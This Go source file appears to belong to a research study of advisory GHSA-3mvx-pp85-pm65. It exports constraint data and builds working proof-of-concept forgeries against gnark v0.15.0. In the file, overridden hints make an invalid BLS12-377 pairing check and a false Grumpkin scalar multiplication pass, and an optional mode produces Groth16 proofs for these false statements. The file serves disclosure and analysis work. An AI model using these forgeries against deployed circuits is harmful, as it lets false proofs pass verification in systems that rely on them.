// Advisory gadgets present only in gnark v0.15.0 (GHSA-3mvx-pp85-pm65), exported in the study's
// JSON format for analyze.py:
//
//	item 2  native BLS12-377 PairingCheck (torus form, R1CS over BW6-761): the scaling factor s is
//	        a hint output and the final torus equation is affine-linear in s, so s can be solved for
//	        any (P, Q). Statements: a valid two-pair check and an invalid one (P2 = P1). Witnesses:
//	        the library hint, and for the invalid statement a forged s computed through the
//	        TorusMillerLoopWithWitness export that setup.sh adds to a local copy of v0.15.0
//	        (spy/zz_spy_export.go.txt).
//	item 3  Grumpkin GLV scalar multiplication (R1CS over BN254): the sub-scalars are tied only to
//	        a hinted copy semu of the scalar. Query: S, Q conditioned, R = [S]Q target. Witnesses:
//	        honest, and both decomposition hints run on S' = 999999 instead of S. The emulated
//	        check needs gnark's commitment; it is supplied as advice (the relaxation of the
//	        paper's certificate study), as in exporter-advisory.
package main

import (
	"encoding/json"
	"fmt"
	"math/big"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"time"

	"github.com/consensys/gnark-crypto/ecc"
	bls12377 "github.com/consensys/gnark-crypto/ecc/bls12-377"
	"github.com/consensys/gnark-crypto/ecc/grumpkin"
	"github.com/consensys/gnark/backend"
	"github.com/consensys/gnark/backend/groth16"
	"github.com/consensys/gnark/constraint"
	csbn "github.com/consensys/gnark/constraint/bn254"
	csbw6 "github.com/consensys/gnark/constraint/bw6-761"
	"github.com/consensys/gnark/constraint/solver"
	"github.com/consensys/gnark/frontend"
	frontendcs "github.com/consensys/gnark/frontend/cs"
	"github.com/consensys/gnark/frontend/cs/r1cs"
	"github.com/consensys/gnark/std/algebra/native/fields_bls12377"
	sw "github.com/consensys/gnark/std/algebra/native/sw_bls12377"
	swg "github.com/consensys/gnark/std/algebra/native/sw_grumpkin"
)

const gnarkVersion = "v0.15.0"

// ---- item 2 ------------------------------------------------------------------------------

type check2 struct {
	P1, P2 sw.G1Affine `gnark:",public"`
	Q1, Q2 sw.G2Affine `gnark:",public"`
}

func (c *check2) Define(api frontend.API) error {
	return sw.PairingCheck(api, []sw.G1Affine{c.P1, c.P2}, []sw.G2Affine{c.Q1, c.Q2})
}

var torusHint = sw.GetHints()[6] // pairingCheckTorusHint

var captured []*big.Int

func capture(_ *big.Int, in, out []*big.Int) error {
	captured = make([]*big.Int, len(in))
	for i, x := range in {
		captured[i] = new(big.Int).Set(x)
	}
	out[0].SetInt64(0)
	return nil
}

func e6Vars(e fields_bls12377.E6) []frontend.Variable {
	return []frontend.Variable{e.B0.A0, e.B0.A1, e.B1.A0, e.B1.A1, e.B2.A0, e.B2.A1}
}

// forgeS computes, for the library's own torus witness y, the scaling factor s that makes the
// final check hold: with z = FrobeniusTorus(y) and res the torus Miller value, the check is
// res = 2z / (1 + s + z²v(1 − s)), i.e. s = (2z/res − 1 − z²v) / (1 − z²v).
type forgeS check2

func (c *forgeS) Define(api frontend.API) error {
	P := []sw.G1Affine{c.P1, c.P2}
	Q := []sw.G2Affine{c.Q1, c.Q2}
	in := []frontend.Variable{}
	for _, p := range P {
		in = append(in, p.X, p.Y)
	}
	for _, q := range Q {
		in = append(in, q.P.X.A0, q.P.X.A1, q.P.Y.A0, q.P.Y.A1)
	}
	h, err := api.NewHint(torusHint, 12, in...)
	if err != nil {
		return err
	}
	var y fields_bls12377.E6
	y.B0.A0, y.B0.A1, y.B1.A0, y.B1.A1, y.B2.A0, y.B2.A1 = h[0], h[1], h[2], h[3], h[4], h[5]
	res := sw.TorusMillerLoopWithWitness(api, P, Q, y)
	z := fields_bls12377.FrobeniusTorus(api, y)
	var one, z2, zsv, num, a, top, bot, s fields_bls12377.E6
	one.SetOne()
	z2.Square(api, z)
	zsv.MulByNonResidue(api, z2)
	num.Double(api, z)
	a.DivUnchecked(api, num, res)
	top.Sub(api, a, one)
	top.Sub(api, top, zsv)
	bot.Sub(api, one, zsv)
	s.DivUnchecked(api, top, bot)
	_, err = api.Compiler().NewHint(capture, 1, append(e6Vars(y), e6Vars(s)...)...)
	return err
}

func replay(_ *big.Int, _ []*big.Int, out []*big.Int) error {
	for i := range out {
		out[i].Set(captured[i])
	}
	return nil
}

// ---- item 3 ------------------------------------------------------------------------------

type grumpkinMul struct {
	S frontend.Variable `gnark:",public"`
	Q swg.G1Affine      `gnark:",public"`
	R swg.G1Affine      `gnark:",public"`
}

func (c *grumpkinMul) Define(api frontend.API) error {
	var res swg.G1Affine
	res.ScalarMul(api, c.Q, c.S)
	res.AssertIsEqual(api, c.R)
	return nil
}

// onOtherScalar runs a hint on S' wherever its inputs carry S (the decomposition hints read S only).
func onOtherScalar(h solver.Hint, s, sPrime *big.Int) solver.Hint {
	return func(mod *big.Int, in, out []*big.Int) error {
		in2 := make([]*big.Int, len(in))
		for i, x := range in {
			in2[i] = x
			if x.Cmp(s) == 0 {
				in2[i] = sPrime
			}
		}
		return h(mod, in2, out)
	}
}

func adviceChallenge(v *big.Int) solver.Hint {
	return func(mod *big.Int, _ []*big.Int, outs []*big.Int) error {
		for _, x := range outs {
			x.Mod(v, mod)
		}
		return nil
	}
}

// ---- export ------------------------------------------------------------------------------

type Term struct {
	Wire  int    `json:"wire"`
	Coeff string `json:"coefficient"`
}
type Row struct {
	L []Term `json:"l"`
	R []Term `json:"r"`
	O []Term `json:"o"`
}
type Export struct {
	Name           string   `json:"name"`
	Source         string   `json:"source"`
	Scope          string   `json:"scope"`
	GoVersion      string   `json:"go_version"`
	Gnark          string   `json:"gnark"`
	Prime          string   `json:"prime"`
	Names          []string `json:"names"`
	Values         []string `json:"values"`
	Fixed          []int    `json:"fixed"`
	Targets        []int    `json:"targets"`
	Rows           []Row    `json:"rows"`
	Public         []string `json:"public_names"`
	Secret         []string `json:"secret_names"`
	Solved         bool     `json:"gnark_solve_passed"`
	CompileSeconds float64  `json:"compile_seconds"`
	SolveSeconds   float64  `json:"solve_seconds"`
}

type system struct {
	field     *big.Int
	ccs       constraint.ConstraintSystem
	compileS  float64
	public    []string
	secret    []string
	rows      []constraint.R1C
	coeff     func(constraint.Term) string
	solveVals func(frontend.Circuit, ...solver.Option) ([]string, error)
}

func compile(curve ecc.ID, c frontend.Circuit) *system {
	f := curve.ScalarField()
	t := time.Now()
	ccs, err := frontend.Compile(f, r1cs.NewBuilder, c)
	if err != nil {
		panic(err)
	}
	s := &system{field: f, ccs: ccs, compileS: time.Since(t).Seconds()}
	values := func(w []*big.Int) []string {
		out := make([]string, len(w))
		for i, v := range w {
			out[i] = v.String()
		}
		return out
	}
	switch sys := ccs.(type) {
	case *csbn.R1CS:
		s.public, s.secret, s.rows = sys.Public, sys.Secret, sys.GetR1Cs()
		s.coeff = func(t constraint.Term) string { return sys.ToBigInt(sys.GetCoefficient(t.CoeffID())).String() }
		s.solveVals = func(a frontend.Circuit, o ...solver.Option) ([]string, error) {
			w, err := frontend.NewWitness(a, f)
			if err != nil {
				return nil, err
			}
			raw, err := sys.Solve(w, o...)
			if err != nil {
				return nil, err
			}
			sol := raw.(*csbn.R1CSSolution)
			b := make([]*big.Int, len(sol.W))
			for i := range sol.W {
				b[i] = new(big.Int)
				sol.W[i].BigInt(b[i])
			}
			return values(b), nil
		}
	case *csbw6.R1CS:
		s.public, s.secret, s.rows = sys.Public, sys.Secret, sys.GetR1Cs()
		s.coeff = func(t constraint.Term) string { return sys.ToBigInt(sys.GetCoefficient(t.CoeffID())).String() }
		s.solveVals = func(a frontend.Circuit, o ...solver.Option) ([]string, error) {
			w, err := frontend.NewWitness(a, f)
			if err != nil {
				return nil, err
			}
			raw, err := sys.Solve(w, o...)
			if err != nil {
				return nil, err
			}
			sol := raw.(*csbw6.R1CSSolution)
			b := make([]*big.Int, len(sol.W))
			for i := range sol.W {
				b[i] = new(big.Int)
				sol.W[i].BigInt(b[i])
			}
			return values(b), nil
		}
	default:
		panic("unsupported system")
	}
	return s
}

func (s *system) export(name, source, scope string, assign frontend.Circuit, isTarget func(string) bool, opts ...solver.Option) {
	t := time.Now()
	vals, err := s.solveVals(assign, opts...)
	if err != nil {
		fmt.Printf("NOT SOLVED %s: %v\n", name, err)
		return
	}
	e := Export{Name: name, Source: source, Scope: scope, GoVersion: runtime.Version(), Gnark: gnarkVersion,
		Prime: s.field.String(), Public: s.public, Secret: s.secret, Solved: true, Values: vals,
		CompileSeconds: s.compileS, SolveSeconds: time.Since(t).Seconds(), Targets: []int{}}
	for i := range vals {
		nm := fmt.Sprintf("internal_%d", i)
		if i < len(s.public) {
			nm = s.public[i]
			if isTarget(nm) {
				e.Targets = append(e.Targets, i)
			} else {
				e.Fixed = append(e.Fixed, i)
			}
		} else if i < len(s.public)+len(s.secret) {
			nm = s.secret[i-len(s.public)]
		}
		e.Names = append(e.Names, nm)
	}
	terms := func(le constraint.LinearExpression) []Term {
		out := []Term{}
		for _, t := range le {
			idx := t.WireID()
			if t.IsConstant() {
				idx = -1
			}
			out = append(out, Term{Wire: idx, Coeff: s.coeff(t)})
		}
		return out
	}
	for _, r := range s.rows {
		e.Rows = append(e.Rows, Row{terms(r.L), terms(r.R), terms(r.O)})
	}
	data, err := json.Marshal(e)
	if err != nil {
		panic(err)
	}
	dir := os.Getenv("ADVISORY_EXPORT_DIR")
	if dir == "" {
		dir = "exports-advisory-v015"
	}
	if err := os.MkdirAll(dir, 0o755); err != nil {
		panic(err)
	}
	if err := os.WriteFile(filepath.Join(dir, name+".json"), append(data, '\n'), 0o644); err != nil {
		panic(err)
	}
	fmt.Printf("EXPORTED %s: constraints=%d wires=%d fixed=%d targets=%d\n", name, len(e.Rows), len(vals), len(e.Fixed), len(e.Targets))
}

// prove runs Groth16 setup, prove and verify on the unmodified circuit at deployed semantics:
// gnark computes any commitment itself, and only the hints named in opts are overridden.
func prove(name string, curve ecc.ID, circuit, assign frontend.Circuit, opts ...solver.Option) {
	f := curve.ScalarField()
	sys, err := frontend.Compile(f, r1cs.NewBuilder, circuit)
	if err != nil {
		fmt.Printf("PROVE %s: compile error: %v\n", name, err)
		return
	}
	pk, vk, err := groth16.Setup(sys)
	if err != nil {
		fmt.Printf("PROVE %s: setup error: %v\n", name, err)
		return
	}
	full, err := frontend.NewWitness(assign, f)
	if err != nil {
		fmt.Printf("PROVE %s: witness error: %v\n", name, err)
		return
	}
	proof, err := groth16.Prove(sys, pk, full, backend.WithSolverOptions(opts...))
	if err != nil {
		fmt.Printf("PROVE %s: prove REJECTED: %.140s\n", name, err.Error())
		return
	}
	public, _ := full.Public()
	fmt.Printf("PROVE %s: proof produced, verify error=%v\n", name, groth16.Verify(proof, vk, public))
}

func never(string) bool { return false }

func main() {
	// item 2
	_, _, g1, g2 := bls12377.Generators()
	var p bls12377.G1Affine
	p.ScalarMultiplication(&g1, big.NewInt(12345))
	// valid: e([a]G1, G2)·e(−G1, [a]G2) = 1, with a Miller-loop product that is not 1 before the
	// final exponentiation (P2 = −P1 with equal Q would make it exactly 1, a degenerate witness).
	var aG2 bls12377.G2Affine
	aG2.ScalarMultiplication(&g2, big.NewInt(12345))
	var negG1 bls12377.G1Affine
	negG1.Neg(&g1)
	valid := check2{P1: sw.NewG1Affine(p), P2: sw.NewG1Affine(negG1), Q1: sw.NewG2Affine(g2), Q2: sw.NewG2Affine(aG2)}
	invalid := check2{P1: sw.NewG1Affine(p), P2: sw.NewG1Affine(p), Q1: sw.NewG2Affine(g2), Q2: sw.NewG2Affine(g2)}
	src2 := "gnark v0.15.0 std/algebra/native/sw_bls12377 PairingCheck, torus form (GHSA-3mvx-pp85-pm65 item 2)"
	chk := compile(ecc.BW6_761, &check2{})
	chk.export("item2-valid-honest", src2, "P, Q conditioned; valid statement", &valid, never)
	inv := invalid
	chk.export("item2-invalid-honest", src2, "P, Q conditioned; invalid statement", &inv, never)
	spy := compile(ecc.BW6_761, &forgeS{})
	fs := forgeS(invalid)
	if _, err := spy.solveVals(&fs, solver.WithHints(capture)); err != nil || captured == nil {
		fmt.Println("FORGE FAILED item 2:", err)
	} else {
		inv2 := invalid
		chk.export("item2-invalid-forged", src2, "P, Q conditioned; invalid statement; s solved from the torus equation",
			&inv2, never, solver.OverrideHint(solver.GetHintID(torusHint), replay))
		if len(os.Args) > 1 && os.Args[1] == "prove" {
			inv3 := invalid
			prove("item2-invalid-forged", ecc.BW6_761, &check2{}, &inv3, solver.OverrideHint(solver.GetHintID(torusHint), replay))
		}
	}

	// item 3
	src3 := "gnark v0.15.0 std/algebra/native/sw_grumpkin ScalarMul (GLV) (GHSA-3mvx-pp85-pm65 item 3)"
	_, gg := grumpkin.Generators()
	sVal, sPrime := big.NewInt(12345), big.NewInt(999999)
	var r, rPrime grumpkin.G1Affine
	r.ScalarMultiplication(&gg, sVal)
	rPrime.ScalarMultiplication(&gg, sPrime)
	pt := func(a grumpkin.G1Affine) swg.G1Affine { return swg.G1Affine{X: a.X.String(), Y: a.Y.String()} }
	gm := compile(ecc.BN254, &grumpkinMul{})
	advice := solver.OverrideHint(solver.GetHintID(frontendcs.Bsb22CommitmentComputePlaceholder),
		adviceChallenge(big.NewInt(1234567891011)))
	isR := func(n string) bool { return strings.HasPrefix(n, "R") }
	gm.export("item3-honest", src3, "S, Q conditioned; R = [S]Q target", &grumpkinMul{S: sVal, Q: pt(gg), R: pt(r)}, isR, advice)
	h := swg.GetHints()
	forged := []solver.Option{advice,
		solver.OverrideHint(solver.GetHintID(h[0]), onOtherScalar(h[0], sVal, sPrime)),
		solver.OverrideHint(solver.GetHintID(h[1]), onOtherScalar(h[1], sVal, sPrime))}
	gm.export("item3-forged", src3, "S, Q conditioned; decomposition hints run on S' = 999999",
		&grumpkinMul{S: sVal, Q: pt(gg), R: pt(rPrime)}, isR, forged...)
	gm.export("item3-forged-claims-honest-R", src3, "control: forged hints with the honest R",
		&grumpkinMul{S: sVal, Q: pt(gg), R: pt(r)}, isR, forged...)
	if len(os.Args) > 1 && os.Args[1] == "prove" {
		real := forged[1:] // the decomposition overrides only; gnark computes the commitment
		prove("item3-honest", ecc.BN254, &grumpkinMul{}, &grumpkinMul{S: sVal, Q: pt(gg), R: pt(r)})
		prove("item3-forged", ecc.BN254, &grumpkinMul{}, &grumpkinMul{S: sVal, Q: pt(gg), R: pt(rPrime)}, real...)
	}
}
